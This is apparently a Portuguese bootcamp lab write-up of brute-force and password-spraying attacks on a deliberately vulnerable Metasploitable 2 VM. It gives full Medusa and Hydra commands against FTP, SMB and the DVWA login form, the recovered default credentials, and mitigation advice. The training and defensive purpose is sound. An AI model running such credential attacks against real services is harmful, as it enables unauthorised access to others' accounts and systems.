# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático do bootcamp Santander Cibersegurança do Zero à Prática (DIO).

**Autor:** Thiago Felipe da Cruz ([@othiagodacruz](https://github.com/othiagodacruz))
Simulação controlada de força bruta em laboratório isolado, com foco em entender o ataque e como mitigá-lo.

## Ambiente de laboratório

- VirtualBox com duas máquinas virtuais em rede **host-only** isolada (sem internet e sem acesso à rede doméstica):
  - **Kali Linux** — máquina atacante, com a ferramenta Medusa.
  - **Metasploitable 2** — máquina alvo, propositalmente vulnerável, feita para treino.
- IP do alvo no laboratório: `192.168.56.101`
- Conectividade validada com `ping 192.168.56.101` a partir da Kali, com respostas abaixo de 1 ms.

## Wordlists

Criadas na Kali com usuários e senhas comuns, seguindo as aulas do projeto:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
cat users.txt pass.txt
```

Arquivos neste repositório: `wordlists/users.txt` e `wordlists/pass.txt`.

![Criação das wordlists na Kali](images/evidencia-1-wordlists.png)

## Cenário 1: força bruta em FTP

Comando executado na Kali:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
```

Resultado: o Medusa testou as combinações das wordlists e encontrou a credencial
`msfadmin` / `msfadmin`, registrada na saída como
`ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`.

![Medusa contra o FTP do alvo](images/evidencia-2-medusa-ftp.png)

## Cenário 2: password spraying em SMB

Comando executado na Kali:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt
```

Resultado: mesma credencial encontrada no SMB, com acesso administrativo:
`ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`.

![Medusa contra o SMB do alvo](images/evidencia-3-medusa-smb.png)

## Validação do acesso com smbclient

Com a credencial obtida, o acesso foi validado listando os compartilhamentos do alvo:

```bash
smbclient -L //192.168.56.101 -U msfadmin%msfadmin
```

O alvo expôs os compartilhamentos `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e o
diretório home do usuário `msfadmin`, confirmando o acesso.

![Validação com smbclient](images/evidencia-4-smbclient.png)

## Cenário 3: força bruta em formulário web (DVWA)

O DVWA (Damn Vulnerable Web Application) já vem instalado no Metasploitable 2 e foi
acessado a partir do navegador da Kali em `http://192.168.56.101/dvwa/`.

![DVWA no navegador da Kali](images/evidencia-5-dvwa.png)

Primeira tentativa com o módulo web-form do Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form -m FORM:"dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```

Resultado: erro. O DVWA responde ao POST de login com redirecionamento HTTP 302 e o
módulo web-form do Medusa não trata esse redirect, retornando
`ERROR: The answer was NOT successfully received, understood, and accepted while trying user 123456: error code 302`.

![Erro 302 do módulo web-form do Medusa](images/evidencia-6-medusa-web-form-erro.png)

Como o enunciado permite experimentar outras ferramentas, o cenário foi concluído com
o Hydra, que trata o formulário web corretamente:

```bash
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

Resultado: credencial padrão encontrada, `admin` / `password`
(`1 of 1 target successfully completed, 1 valid password found`).

![Hydra contra o formulário do DVWA](images/evidencia-7-hydra-dvwa.png)

## O que aprendi

- Como um ataque de brute force / password spraying funciona na prática: uma ferramenta
  automatiza tentativas de login combinando listas de usuários e senhas comuns até acertar.
- Senhas fracas, padrão ou iguais ao nome do usuário caem em segundos: a credencial do
  alvo estava nas duas wordlists pequenas usadas no laboratório.
- A mesma credencial fraca abriu dois serviços diferentes, FTP e SMB, e no SMB ainda
  com acesso administrativo. Reutilização de senha multiplica o impacto.
- Serviços antigos e desnecessários expostos, como FTP e SMB sem proteção, são portas
  de entrada mesmo sem nenhuma falha sofisticada.
- Cada ferramenta tem limite: o módulo web-form do Medusa não tratou o redirect 302 do
  DVWA, e trocar para o Hydra resolveu o mesmo cenário sem mudar as wordlists.

## Mitigação e prevenção

- Senhas longas e únicas, com gerenciador de senhas. Nunca senha igual ao usuário ou padrão de fábrica.
- Autenticação multifator (MFA) sempre que possível.
- Bloqueio/limitação de tentativas e atraso progressivo após falhas de login.
- Desativar serviços desnecessários e manter sistemas atualizados.
- Monitorar logs de autenticação e alertar sobre tentativas repetidas.
- Nunca expor serviços como SMB e FTP diretamente à internet; restringir por rede e firewall.

## Aviso

Todos os testes foram feitos em ambiente de laboratório isolado, contra uma máquina
propositalmente vulnerável criada para treino. Nenhum sistema real foi alvo.
